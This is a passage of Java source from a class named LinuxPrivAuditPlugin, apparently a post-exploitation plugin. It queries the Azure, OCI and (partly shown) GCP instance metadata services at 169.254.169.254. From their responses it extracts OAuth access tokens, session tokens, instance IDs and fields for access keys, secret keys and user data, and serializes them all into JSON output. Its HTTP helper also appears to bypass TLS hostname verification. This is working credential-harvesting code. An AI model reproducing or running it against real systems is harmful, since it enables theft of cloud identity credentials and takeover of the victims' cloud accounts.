                    raw.put("default_token", body);
                    e.put("role_name", "default");
                    e.put("session_token", extractJsonStr(body, "access_token"));
                }
            }
            if (System.currentTimeMillis() < deadline) {
                try {
                    Object[] projResp = doHttp("GET", baseUrl + "/project/project-id", h, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                    if (((Integer) projResp[0]).intValue() == 200) raw.put("project_id", ((String) projResp[1]).trim());
                } catch (Throwable ignored) {}
            }
        } catch (Throwable t) {
            e.put("error", t.getClass().getSimpleName() + ": " + String.valueOf(t.getMessage()));
        }
        return e;
    }

    private static Map probeAzureImds(long deadline) {
        Map e = newImdsEntry("azure", "2021-02-01");
        Map raw = (Map) e.get("raw_responses");
        String baseUrl = "http://169.254.169.254";
        Map h = new LinkedHashMap();
        h.put("Metadata", "true");
        try {
            Object[] instResp = doHttp("GET", baseUrl + "/metadata/instance?api-version=2021-02-01", h, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
            if (((Integer) instResp[0]).intValue() == 200) {
                e.put("reachable", Boolean.TRUE);
                String body = (String) instResp[1];
                raw.put("instance", body);
                e.put("instance_id", extractJsonStr(body, "vmId"));
            }
            if (System.currentTimeMillis() < deadline) {
                Object[] tokResp = doHttp("GET", baseUrl + "/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", h, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
                if (((Integer) tokResp[0]).intValue() == 200) {
                    e.put("reachable", Boolean.TRUE);
                    String body = (String) tokResp[1];
                    raw.put("identity_token", body);
                    e.put("session_token", extractJsonStr(body, "access_token"));
                    e.put("expiration", extractJsonStr(body, "expires_on"));
                }
            }
        } catch (Throwable t) {
            e.put("error", t.getClass().getSimpleName() + ": " + String.valueOf(t.getMessage()));
        }
        return e;
    }

    private static Map probeOciImds(long deadline) {
        Map e = newImdsEntry("oci", "v2");
        Map raw = (Map) e.get("raw_responses");
        Map h = new LinkedHashMap();
        h.put("Authorization", "Bearer Oracle");
        try {
            Object[] resp = doHttp("GET", "http://169.254.169.254/opc/v2/instance/", h, null, null, IMDS_CONNECT_TIMEOUT_MS, IMDS_READ_TIMEOUT_MS);
            if (((Integer) resp[0]).intValue() == 200) {
                e.put("reachable", Boolean.TRUE);
                String body = (String) resp[1];
                raw.put("instance", body);
                e.put("instance_id", extractJsonStr(body, "id"));
            }
        } catch (Throwable t) {
            e.put("error", t.getClass().getSimpleName() + ": " + String.valueOf(t.getMessage()));
        }
        return e;
    }

    private static void appendImdsEntry(StringBuffer sb, Map e) {
        sb.append('{');
        kvStr(sb, "provider", String.valueOf(e.get("provider")), false);
        kvStr(sb, "version", String.valueOf(e.get("version")), true);
        sb.append(",\"reachable\":").append(Boolean.TRUE.equals(e.get("reachable")));
        kvStr(sb, "role_name", String.valueOf(e.get("role_name")), true);
        kvStr(sb, "access_key_id", String.valueOf(e.get("access_key_id")), true);
        kvStr(sb, "secret_access_key", String.valueOf(e.get("secret_access_key")), true);
        kvStr(sb, "session_token", String.valueOf(e.get("session_token")), true);
        kvStr(sb, "expiration", String.valueOf(e.get("expiration")), true);
        kvStr(sb, "instance_id", String.valueOf(e.get("instance_id")), true);
        kvStr(sb, "user_data", String.valueOf(e.get("user_data")), true);
        sb.append(",\"raw_responses\":{");
        Map raw = (Map) e.get("raw_responses");
        boolean first = true;
        for (Iterator it = raw.entrySet().iterator(); it.hasNext();) {
            Map.Entry entry = (Map.Entry) it.next();
            kvStr(sb, String.valueOf(entry.getKey()), String.valueOf(entry.getValue()), !first);
            first = false;
        }
        sb.append('}');
        kvStr(sb, "error", String.valueOf(e.get("error")), true);
        sb.append('}');
    }

    // ==================== HTTP & Utility Helpers ====================

    private static Object[] doHttp(
            String method, String urlStr, Map headers, byte[] body,
            SSLSocketFactory sslFactory, int connTimeoutMs, int readTimeoutMs) throws Exception {
        URL url = new URL(urlStr);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        if (conn instanceof HttpsURLConnection) {
            HttpsURLConnection hconn = (HttpsURLConnection) conn;
            if (sslFactory != null) hconn.setSSLSocketFactory(sslFactory);
            hconn.setHostnameVerifier(new LinuxPrivAuditPlugin());
        }
        conn.setRequestMethod(method);
        conn.setConnectTimeout(connTimeoutMs);
        conn.setReadTimeout(readTimeoutMs);
        conn.setInstanceFollowRedirects(false);
        if (headers != null) {
            for (Iterator it = headers.entrySet().iterator(); it.hasNext();) {
                Map.Entry entry = (Map.Entry) it.next();
                conn.setRequestProperty(String.valueOf(entry.getKey()), String.valueOf(entry.getValue()));
            }
        }
        if (body != null) {
            conn.setDoOutput(true);
            OutputStream os = conn.getOutputStream();
            try {
                if (body.length > 0) os.write(body);
                os.flush();
            } finally {
                os.close();
            }
        }
        int status = conn.getResponseCode();
        InputStream is = status >= 400 ? conn.getErrorStream() : conn.getInputStream();
        String text = "";
        if (is != null) {
            try {
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                byte[] buf = new byte[4096];
                int n;
                while ((n = is.read(buf)) >= 0) {
                    if (bos.size() + n > MAX_SMALL_FILE_BYTES) {
                        bos.write(buf, 0, MAX_SMALL_FILE_BYTES - bos.size());
                        break;
                    }
                    bos.write(buf, 0, n);
                }
                text = new String(bos.toByteArray(), "UTF-8");
            } finally {
                try { is.close(); } catch (Throwable ignored) {}
            }
        }
        return new Object[]{new Integer(status), text};
    }

    private static String extractJsonStr(String json, String fieldName) {
        if (json == null || json.length() == 0) return "";
        String needle = "\"" + fieldName + "\"";
        int idx = json.indexOf(needle);
        if (idx < 0) return "";
        int colon = json.indexOf(':', idx + needle.length());
        if (colon < 0) return "";
        int pos = colon + 1;
        while (pos < json.length() && (json.charAt(pos) == ' ' || json.charAt(pos) == '\t' || json.charAt(pos) == '\r' || json.charAt(pos) == '\n')) pos++;
        if (pos >= json.length() || json.charAt(pos) != '"') return "";
        pos++;
        StringBuffer out = new StringBuffer();
        while (pos < json.length()) {
            char c = json.charAt(pos++);
            if (c == '"') break;
            if (c == '\\' && pos < json.length()) {
                char esc = json.charAt(pos++);
                if (esc == 'n') out.append('\n');
                else if (esc == 'r') out.append('\r');
                else if (esc == 't') out.append('\t');
                else out.append(esc);
            } else {
                out.append(c);
            }
        }
        return out.toString();
    }

    private static boolean extractJsonBool(String json, String fieldName) {
        if (json == null || json.length() == 0) return false;
        String needle = "\"" + fieldName + "\"";
        int idx = json.indexOf(needle);
        if (idx < 0) return false;
        int colon = json.indexOf(':', idx + needle.length());
        if (colon < 0) return false;
        int pos = colon + 1;
        while (pos < json.length() && (json.charAt(pos) == ' ' || json.charAt(pos) == '\t' || json.charAt(pos) == '\r' || json.charAt(pos) == '\n')) pos++;
        return json.regionMatches(true, pos, "true", 0, 4);
    }

    private static String firstNonEmptyLine(String s) {
        if (s == null || s.length() == 0) return "";
        String[] lines = s.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String t = lines[i].trim();
            if (t.length() > 0) return t;
        }
        return "";
    }

    private static String readFileText(String path, int maxBytes) {
        FileInputStream fis = null;
        try {
            File f = new File(path);
            if (!f.exists() || !f.canRead()) return null;
            fis = new FileInputStream(f);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int n;
            while ((n = fis.read(buf)) >= 0) {
                if (bos.size() + n >= maxBytes) {
                    bos.write(buf, 0, maxBytes - bos.size());
                    break;
                }
                bos.write(buf, 0, n);
            }
            return new String(bos.toByteArray(), "UTF-8");
        } catch (Throwable ignored) {
            return null;
        } finally {
            if (fis != null) {
                try { fis.close(); } catch (Throwable ignored) {}
            }
        }
    }

    private static String safeEnv(String name, String def) {
        try {
            String v = System.getenv(name);
            return (v != null && v.length() > 0) ? v : def;
        } catch (Throwable ignored) {
            return def;
        }
    }

    private static String toOctal4(int mode) {
        String s = Integer.toOctalString(mode);
        while (s.length() < 4) s = "0" + s;
        return s;
    }

    private static String argStr(Map args, String key, String def) {
        if (args == null) return def;
        Object v = args.get(key);
        if (v == null) return def;
        if (v instanceof byte[]) {
            byte[] b = (byte[]) v;
            if (b.length == 0) return def;
            try { return new String(b, "UTF-8"); } catch (Throwable t) { return new String(b); }
        }
        String s = String.valueOf(v);
        return s.length() == 0 ? def : s;
    }

    private static int argInt(Map args, String key, int def) {
        String s = argStr(args, key, "").trim();
        if (s.length() == 0) return def;
        try { return Integer.parseInt(s); } catch (Throwable ignored) { return def; }
    }

    private static byte[] utf8Bytes(String s) {
        if (s == null) return new byte[0];
        try { return s.getBytes("UTF-8"); } catch (Throwable t) { return s.getBytes(); }
    }

    private static void kvStr(StringBuffer sb, String k, String v, boolean comma) {
        if (comma) sb.append(',');
        sb.append(js(k)).append(':').append(js(v));
    }

    private static void jStrArr(StringBuffer sb, List items) {
        sb.append('[');
        for (int i = 0; i < items.size(); i++) {
            if (i > 0) sb.append(',');
            sb.append(js(String.valueOf(items.get(i))));
        }
        sb.append(']');
    }

    private static String js(String s) {
        if (s == null) return "null";
        StringBuffer sb = new StringBuffer(s.length() + 4);
        sb.append('"');
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c == '"') sb.append("\\\"");
            else if (c == '\\') sb.append("\\\\");
            else if (c == '\n') sb.append("\\n");
            else if (c == '\r') sb.append("\\r");
            else if (c == '\t') sb.append("\\t");
            else if (c < 0x20) {
                String h = Integer.toHexString(c);
                sb.append("\\u00").append(h.length() < 2 ? "0" : "").append(h);
            } else {
                sb.append(c);
            }
        }
        return sb.append('"').toString();
    }

    private static void setErr(Map out, String code, String msg) {
        out.put("ok", "0");
        out.put("error_code", code);
        out.put("error_message", msg != null ? msg : code);
    }
}
